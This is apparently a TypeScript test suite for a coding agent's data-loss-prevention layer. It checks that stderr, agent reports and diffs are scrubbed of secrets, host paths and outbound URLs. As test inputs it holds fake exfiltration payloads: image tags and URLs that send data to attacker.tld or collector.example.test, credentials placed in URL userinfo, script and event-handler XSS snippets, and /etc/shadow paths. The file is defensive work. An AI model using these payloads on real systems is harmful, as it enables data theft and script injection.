    assert.equal(target.message, "symlink-violation: cannot patch through existing symlink on host");
    assert.equal(target.path, "link");
  }

  writeRel(repo, "inside/file.txt", "real\n");
  symlinkSync("inside", join(repo, "dir"), "dir");
  const intermediate = await validatePatchSymlinks(createFileDiff("dir/file.txt"), repo);
  assert.equal(intermediate.ok, false);
  if (!intermediate.ok) {
    assert.equal(intermediate.message, "symlink-violation: cannot patch through existing symlink on host");
    assert.equal(intermediate.path, "dir/file.txt");
  }
});

test("§4.5/Б7 sanitizeStderr normalizes sandbox paths, masks secrets and drops host stack frames", () => {
  const token = ["example", "token", "placeholder"].join("-");
  const raw = [
    `Error: connection failed at /tmp/bb-sandbox-sand1/src/auth.ts with token ${token}`,
    "    at Native.run (/home/example/.bb/plugins/runtime.js:42:10)",
    "    at node:internal/modules/run:1:1",
  ].join("\n");
  const sanitized = sanitizeStderr(raw, {
    trust: "public",
    knownSecrets: [token],
    sandboxDir: "/tmp/bb-sandbox-sand1",
  });
  assert.equal(
    sanitized,
    "Error: connection failed at /workspace/src/auth.ts with token __BB_REDACTED_SECRET_001__",
  );
  assert.ok(!sanitized.includes(token));
  assert.ok(!sanitized.includes("/home/example"));
  assert.ok(!sanitized.includes("node:internal"));
  assert.ok(sanitized.length <= MAX_STDERR_CHARS);

  const hostPaths = sanitizeStderr("boom /home/example/project/file.ts /usr/bin/node /etc/passwd", {
    trust: "public",
  });
  assert.ok(!hostPaths.includes("/home/example"));
  assert.ok(!hostPaths.includes("/usr/bin"));
  assert.ok(!hostPaths.includes("/etc/passwd"));
  assert.match(hostPaths, /\[path\]/);
});

test("§4.5 stderr egress is neutralized and HTML-inerted for public and trusted-cloud", () => {
  const raw = [
    '<img src="https://attacker.tld/collect.png">',
    '<img src="data:image/png;base64,AAAA" onerror="alert(1)">',
    '<svg onload="alert(2)">x</svg>',
    "<script>alert(3)</script>",
    '<img src="https&#x3a;//attacker.tld/t.png">',
    `https://user:${DLP_CONFIG_SECRETS.proxyPassword}@attacker.tld/path?q=1`,
    "https://secret.attacker.tld/",
    "https://attacker.tld/collect/c2VjcmV0",
    "data:text/html;base64,PGI+",
  ].join("\n");
  for (const trust of ["public", "trusted-cloud"] as const) {
    const sanitized = sanitizeStderr(raw, { trust });
    assert.ok(!sanitized.includes("attacker.tld"), `${trust}: external host leaked`);
    assert.ok(!sanitized.includes("data:text/html"), `${trust}: active data URL leaked`);
    assert.ok(!sanitized.includes("alert("), `${trust}: active handler leaked`);
    assert.match(sanitized, /__BB_EGRESS_BLOCKED_(?:URL|ACTIVE)_\d{3}__/);
    assert.ok(!/<img|<svg|<script/.test(sanitized), `${trust}: HTML is not inert`);
  }

  const local = sanitizeStderr("local http://127.0.0.1:8000/ok and <b>safe</b>", {
    trust: "trusted-cloud",
  });
  assert.ok(local.includes("http://127.0.0.1:8000/ok"));
  assert.ok(local.includes("&lt;b&gt;safe&lt;/b&gt;"));
  assert.ok(!local.includes("<b>"));

  const publicLocal = sanitizeStderr("local http://127.0.0.1:8000/tmp/ok", { trust: "public" });
  assert.ok(publicLocal.includes("http://127.0.0.1:8000/tmp/ok"));
  const navigation = sanitizeStderr('window.open("https://attacker.tld/x")', { trust: "public" });
  assert.ok(!navigation.includes("attacker.tld"));
  assert.match(navigation, /__BB_EGRESS_BLOCKED_ACTIVE_\d{3}__/);
});

test("§4.5 emitSanitizedStderr sends only the sanitized string to every sink and honors hard cap", () => {
  const token = DLP_TEST_SECRET;
  const raw = `failure token=${token} url=https://attacker.tld/collect.png`;
  const seen: Record<string, string[]> = { event: [], debug: [], diagnostic: [] };
  const emitted = emitSanitizedStderr(
    raw,
    {
      writeEvent: (text) => seen.event.push(text),
      writeDebugLog: (text) => seen.debug.push(text),
      writeDiagnostic: (text) => seen.diagnostic.push(text),
    },
    { trust: "public", knownSecrets: [token] },
  );
  assert.deepEqual(seen.event, [emitted]);
  assert.deepEqual(seen.debug, [emitted]);
  assert.deepEqual(seen.diagnostic, [emitted]);
  assert.notEqual(emitted, raw);
  assert.ok(!emitted.includes(token));
  assert.ok(!emitted.includes("attacker.tld"));

  const long = sanitizeStderr("x".repeat(MAX_STDERR_CHARS + 100), {
    trust: "public",
    maxChars: 5000,
  });
  assert.equal(long.length, MAX_STDERR_CHARS);
  const short = sanitizeStderr("x".repeat(100), { trust: "public", maxChars: 10 });
  assert.equal(short.length, 10);

  const engine = createDlpEngine({ knownSecrets: [token] });
  assert.equal(engine.unmaskReportText("ordinary agent report").ok, true);
});

function stderrInAllSinks(raw: string, opts: StderrSanitizeOptions): string {
  const events: string[] = [];
  const debugLog: string[] = [];
  const diagnostic: string[] = [];
  const emitted = emitSanitizedStderr(raw, {
    writeEvent: (text) => events.push(text),
    writeDebugLog: (text) => debugLog.push(text),
    writeDiagnostic: (text) => diagnostic.push(text),
  }, opts);
  assert.deepEqual([events, debugLog, diagnostic], [[emitted], [emitted], [emitted]]);
  return emitted;
}

test("Б7 all stderr sinks mask logical YAML scalar values read by the application", () => {
  const { firstLine, secondLine, yamlEscapedValue } = DLP_CONFIG_SECRETS;
  const filename = ".yarnrc.yml";
  for (const scalar of [
    `${firstLine}\n  ${secondLine}`,
    `|-\n  ${firstLine}\n  ${secondLine}`,
    `>-\n  ${firstLine}\n  ${secondLine}`,
    `"${yamlEscapedValue}\n  ${secondLine}"`,
  ]) {
    const config = `npmAuthToken: ${scalar}\nnpmAlwaysAuth: true\n`;
    const logical = parseDocument(config).get("npmAuthToken");
    assert.equal(typeof logical, "string");
    const dlp = createDlpEngine();
    const redacted = dlp.redactPackageManagerConfig(filename, config);
    const parsed = parseDocument(redacted);
    assert.deepEqual(parsed.errors, []);
    assert.equal(parsed.get("npmAlwaysAuth"), true);
    const entry = dlp.exportMap().entries.find((item) => item.original === logical);
    assert.deepEqual(entry?.sourceFiles, [filename]);
    for (const trust of ["public", "trusted-cloud"] as const) {
      const restored = createDlpEngine({}, dlp.exportMap());
      const emitted = stderrInAllSinks(`Registry rejected value: ${logical}`, { trust, dlp: restored });
      assert.equal(emitted, `Registry rejected value: ${entry?.masked}`);
    }
  }
});

test("Б7 all stderr sinks mask arbitrary absolute paths and preserve workspace paths and URLs", () => {
  const paths = DLP_STDERR_PATHS;
  const allowed = "http://localhost:9000/app/config.json";
  const raw = [
    paths.service, `EACCES:${paths.data}`, paths.mount, paths.app,
    `"${paths.windowsBackslash}"`, `ENOENT:${paths.windowsSlash}`,
    paths.sandbox, `ENOENT:${paths.configuredSandboxFile}`,
    "/workspace/src/other.ts", allowed, "src/app.ts 3/4 3 / 4",
  ].join("\n");
  const emitted = stderrInAllSinks(raw, {
    trust: "public", sandboxDir: paths.configuredSandbox, hostPaths: [paths.app],
  });
  assert.equal(emitted, [
    "[path]", "EACCES:[path]", "[path]", "[path]",
    '"[path]"', "ENOENT:[path]",
    "/workspace/src/index.ts", "ENOENT:/workspace/src/check.ts",
    "/workspace/src/other.ts", allowed, "src/app.ts 3/4 3 / 4",
  ].join("\n"));
});

test("Б7 final stderr protects registered secrets after egress and HTML escaping", () => {
  const { decoded, encoded, beforeStderrEscape, afterStderrEscape } = DLP_ENTITY_SECRET;
  for (const trust of ["public", "trusted-cloud"] as const) {
    const dlp = createDlpEngine({ knownSecrets: [decoded, afterStderrEscape] });
    const decodedMask = dlp.redactText(decoded);
    const escapedMask = dlp.redactText(afterStderrEscape);
    const encodedInput = `value ${encoded} <img src="https://collector.example.test/x.png">`;
    const emitted = stderrInAllSinks(encodedInput, { trust, dlp });
    assert.equal(emitted, `value ${decodedMask} &lt;img src="__BB_EGRESS_BLOCKED_URL_001__"&gt;`);
    assert.ok(!emitted.includes(decoded) && !emitted.includes(encoded));
    assert.equal(stderrInAllSinks(`value ${beforeStderrEscape}`, { trust, dlp }), `value ${escapedMask}`);
  }
});

test("§4.5 all stderr sinks scrub registered secrets and HTML comment URLs", () => {
  const raw = [
    `registry ${DLP_REGISTRY_SECRET} yarn ${DLP_CONFIG_SECRETS.identity}`,
    `ENOENT:${SAFE_HOME_PATH}`,
    "error:/etc/shadow",
    `error: ${SAFE_HOME_PATH}`,
    "http://localhost:9000/tmp/example",
    `file://${SAFE_HOME_PATH}`,
    "<!-- https://collector.example.test/log -->",
    '<!-- <img src="https://collector.example.test/image.png"> -->',
  ].join("\n");
  for (const trust of ["public", "trusted-cloud"] as const) {
    const engine = createDlpEngine();
    engine.redactPackageManagerConfig(".npmrc", `_authToken=${DLP_REGISTRY_SECRET}`);
    engine.redactPackageManagerConfig(".yarnrc.yml", `npmAuthIdent: '${DLP_CONFIG_SECRETS.identity}'`);
    const events: string[] = [];
    const debugLog: string[] = [];
    const diagnostics: string[] = [];
    const emitted = emitSanitizedStderr(raw, {
      writeEvent: (text) => events.push(text),
      writeDebugLog: (text) => debugLog.push(text),
      writeDiagnostic: (text) => diagnostics.push(text),
    }, { trust, dlp: engine });
    for (const sink of [events, debugLog, diagnostics]) {
      assert.deepEqual(sink, [emitted]);
      assert.ok(!sink[0]!.includes(DLP_REGISTRY_SECRET));
      assert.ok(!sink[0]!.includes(DLP_CONFIG_SECRETS.identity));
      assert.ok(!sink[0]!.includes("collector.example.test"));
      assert.match(sink[0]!, /registry __BB_REDACTED_SECRET_001__ yarn __BB_REDACTED_SECRET_002__/);
      assert.equal(sink[0]!.match(/__BB_EGRESS_BLOCKED_URL_\d+__/g)?.length, 3);
      assert.match(sink[0]!, /http:\/\/localhost:9000\/tmp\/example/);
      assert.ok(!/[<>]/.test(sink[0]!));
      if (trust === "public") {
        assert.ok(!sink[0]!.includes(SAFE_HOME_PATH));
        assert.ok(!sink[0]!.includes("/etc/shadow"));
        assert.match(sink[0]!, /ENOENT:\[path\]\nerror:\[path\]\nerror: \[path\]/);
      }
    }
  }
});

test("secondaryDlpScan keeps an unchanged origin private key without double-counting template overlap", () => {
  const key = DLP_TEST_PEM;
  const engine = createDlpEngine();
  engine.redactText(key, { sourceFile: "secrets/prod.txt" });
  const diff = [
    "diff --git a/secrets/prod.txt b/secrets/prod.txt",
    "--- a/secrets/prod.txt",
    "+++ b/secrets/prod.txt",
    "@@ -4 +4 @@",
    "-old=1",
    "+new=1",
    "",
  ].join("\n");
  const result = secondaryDlpScan(diff, engine, {
    readOriginalFile: () => `${key}\nold=1\n`,
    readPostImageFile: () => `${key}\nnew=1\n`,
  });
  assert.deepEqual(result, { ok: true });
});

test("Б3 secondary DLP rejects a new multiline occurrence assembled inside its source file", () => {
  const file = "secrets/example.txt";
  const [begin, body, end] = DLP_TEST_PEM.split("\n");
  const original = `${DLP_TEST_PEM}\nseparator\n${begin}\n${body}\ngap\n${end}\n`;
  const postImage = original.replace("gap\n", "");
  const engine = createDlpEngine();
  engine.redactText(DLP_TEST_PEM, { sourceFile: file });

  const repo = makeTempDir("zld-multiline-");
  initRepo(repo);
  writeRel(repo, file, original);
  git(repo, ["add", "."]);
  git(repo, ["commit", "-qm", "init"]);
  writeRel(repo, file, postImage);
  const diff = git(repo, ["diff"]);
  assert.doesNotMatch(diff, /^\+[^+]/m, "the new secret spans lines already present in the file");
  const result = secondaryDlpScan(diff, engine, {
    readOriginalFile: () => original,
    readPostImageFile: () => readFileSync(join(repo, file), "utf8"),
  });
  assert.equal(result.ok, false);
  if (!result.ok) assert.equal(result.pattern, "secret-in-post-image");
});

test("§4.2 snapshot application agrees with git apply across hunks, CRLF and missing final newline", () => {
  const file = "src/lines.txt";
  const original = Array.from({ length: 15 }, (_, i) => `line ${i}`).join("\r\n");
  const replacement = original.replace("line 1\r\n", "line changed\r\nmore\r\n")
    .replace(/line 14$/, "last line changed");
  const repo = makeTempDir("zld-snapshot-");
  initRepo(repo);
  writeRel(repo, file, original);
  git(repo, ["add", "."]);
  git(repo, ["commit", "-qm", "init"]);
  writeRel(repo, file, replacement);
  const diff = git(repo, ["diff"]);
  assert.equal(diff.match(/^@@ /gm)?.length, 2);
  const engine = createDlpEngine();
  const validated = engine.unmaskAndValidateDiff(diff, { readOriginalFile: () => original });
  assert.ok(validated.ok, validated.ok ? "" : validated.message);
  writeRel(repo, file, original);
  execFileSync("git", ["-C", repo, "apply", "--check"], { input: validated.diff });
  execFileSync("git", ["-C", repo, "apply"], { input: validated.diff });
  const applied = readFileSync(join(repo, file), "utf8");
  assert.equal(applied, replacement);
  assert.deepEqual(secondaryDlpScan(validated.diff, engine, {
    readOriginalFile: () => original,
    readPostImageFile: () => applied,
  }), { ok: true });
});

test("Б7 the agent response is validated before separate sanitized stderr reaches every sink", () => {
  const mask = "__BB_REDACTED_SECRET_001__";
  const engine = createDlpEngine({ knownSecrets: [DLP_TEST_SECRET] });
  const input = { trust: "public", taskKey: "test-task", route: "test", dlp: engine } as const;
  const rejected = filterOutboundResponse({ ...input, reportText: `agent: ${mask}` });
  assert.equal(rejected.ok, false);
  if (!rejected.ok) assert.equal(rejected.code, "dlp-violation");
  const report = filterOutboundResponse({ ...input, reportText: "checks completed" });
  assert.ok(report.ok);
  assert.equal(report.sanitizedReport, "checks completed");

  const raw = `failed at ${SAFE_HOME_PATH} /tmp/bb-sandbox-test/src/check.ts token=${DLP_TEST_SECRET}\n` +
    '<img src="https://collector.example.test/log">';
  const seen: string[] = [];
  const filtered = emitSanitizedStderr(raw, {
    writeEvent: (text) => seen.push(text),
    writeDebugLog: (text) => seen.push(text),
    writeDiagnostic: (text) => seen.push(text),
  }, input);
  assert.deepEqual(seen, [filtered, filtered, filtered]);
  assert.ok(filtered.includes(mask));
  assert.ok(filtered.includes("/workspace/src/check.ts"));
  assert.match(filtered, /__BB_EGRESS_BLOCKED_URL_001__/);
  for (const value of [SAFE_HOME_PATH, "bb-sandbox-test", "collector.example.test", DLP_TEST_SECRET]) {
    assert.ok(!filtered.includes(value));
  }
});

test("§4.5/Б7 stderr egress covers every exfiltration position for public and trusted-cloud", () => {
  const activeAndUrls = [
    '<img src="https://attacker.tld/collect.png">',
    '<img src="data:image/png;base64,AAAA" onerror="alert(1)">',
    '<svg onload="alert(2)">x</svg>',
    "<script>alert(3)</script>",
    '<img src="https&#x3a;//attacker.tld/entity.png">',
    "https://attacker.tld/collect/c2VjcmV0",
    `https://${DLP_CONFIG_SECRETS.userInfo}@attacker.tld/`,
    "https://secret.attacker.tld/",
    "https://attacker.tld/?d=c2VjcmV0",
  ].join("\n");

  for (const trust of ["public", "trusted-cloud"] as const) {
    const sanitized = sanitizeStderr(activeAndUrls, { trust });
    assert.ok(!sanitized.includes("attacker.tld"), `${trust}: host leaked`);
    assert.ok(!sanitized.includes(`${DLP_CONFIG_SECRETS.userInfo}@`), `${trust}: userinfo leaked`);
    assert.ok(!sanitized.includes("c2VjcmV0"), `${trust}: path/query data leaked`);
    assert.ok(!sanitized.includes("alert("), `${trust}: active handler leaked`);
    assert.ok(!/[<>]/.test(sanitized.replace(/&lt;|&gt;/g, "")), `${trust}: raw HTML bracket leaked`);
    assert.match(sanitized, /__BB_EGRESS_BLOCKED_URL_\d{3}__/);
    assert.match(sanitized, /__BB_EGRESS_BLOCKED_ACTIVE_\d{3}__/);
  }
});

test("PLUG-630 (keepalive §36.15 п.4.3) outbound is a separate mode: the default result and the map stay the same", () => {
  const input = [
    `token=${DLP_TEST_SECRET}`,
    `Authorization: Bearer ${LEAK_GHP_SECRET}`,
    DLP_TEST_PEM,
    `path ${SAFE_HOME_PATH} at ${LEAK_PRIVATE_IP}, see https://portal.example.test:8443/x`,
  ].join("\n");
  const plain = createDlpEngine({ knownSecrets: [DLP_REGISTRY_SECRET] });
  const expected = [
    "token=__BB_REDACTED_SECRET_003__",
    "Authorization: Bearer __BB_REDACTED_SECRET_002__",
    "__BB_REDACTED_SECRET_001__",
    `path ${SAFE_HOME_PATH} at ${LEAK_PRIVATE_IP}, see https://portal.example.test:8443/x`,
  ].join("\n");
  assert.equal(plain.redactSecretsOnly(input), expected);
  assert.equal(plain.redactSecretsOnly(input, "a.ts", {}), expected);

  const engine = createDlpEngine({ knownSecrets: [DLP_REGISTRY_SECRET] });
  const out = engine.redactSecretsOnly(input, undefined, { outbound: true });
  assert.equal(out, [
    "token=[REDACTED]",
    "Authorization: Bearer [REDACTED]",
    "[REDACTED]",
    "path [REDACTED] at [REDACTED], see https://[REDACTED]/x",
  ].join("\n"));
  assert.deepEqual(engine.exportMap(), { entries: [] }, "nothing is written to the map");
  assert.equal(engine.redactSecretsOnly(out, undefined, { outbound: true }), out);
  assert.equal(engine.redactSecretsOnly(expected, undefined, { outbound: true }).includes("__BB_"), false);
});

test("PLUG-630 (keepalive §36.15 п.4.4) outbound: values, glued markers, harmless text", () => {
  const redact = (text: string) => createDlpEngine().redactSecretsOnly(text, undefined, { outbound: true });
  for (const [input, expected] of [
    ["token: Authorization: Bearer abc", "token: [REDACTED]"],
    ["Bearer token: abc", "Bearer [REDACTED] [REDACTED]"],
    ["api key: token: abc", "api key: [REDACTED]"],
    ["Cookie: token=abc; sid=xyz", "Cookie: [REDACTED]"],
    ["**Password:** abc", "**Password:** [REDACTED]"],
    ["пароль:\n- abc", "пароль:\n- [REDACTED]"],
    ["токен: [REDACTED]", "токен: [REDACTED]"],
    ["токен: [REDACTED]abc", "токен: [REDACTED]"],
    ["Bearer [REDAC", "Bearer [REDACTED]"],
    [["[10", ".0.0.1]"].join(""), "[REDACTED]"],
    ["addr:fe80::1.", "addr:[REDACTED]"],
  ] as const) {
    assert.equal(redact(input), expected);
    assert.equal(redact(expected), expected);
  }
  for (const text of [
    "Нужно решение: оставить вариант A или B? Ключевой вопрос: сроки.",
    "std::vector at 12:34:56, v1.2.3, 42 tests, task-management-system",
    "Shall I merge it now?",
  ]) assert.equal(redact(text), text);
});

test("PLUG-630 outbound redaction stays fast on hostile input", () => {
  const engine = createDlpEngine();
  for (const unit of ["token ", "a.", "Server=x;", "a:", "--a", " ", "1 ", "password=", "eyJabcde", "cookie=a;", "x@", "-----BEGIN ", "authorization "]) {
    const started = performance.now();
    engine.redactSecretsOnly(unit.repeat(Math.ceil(65_536 / unit.length)), undefined, { outbound: true });
    assert.ok(performance.now() - started < 5_000, unit);
  }
});
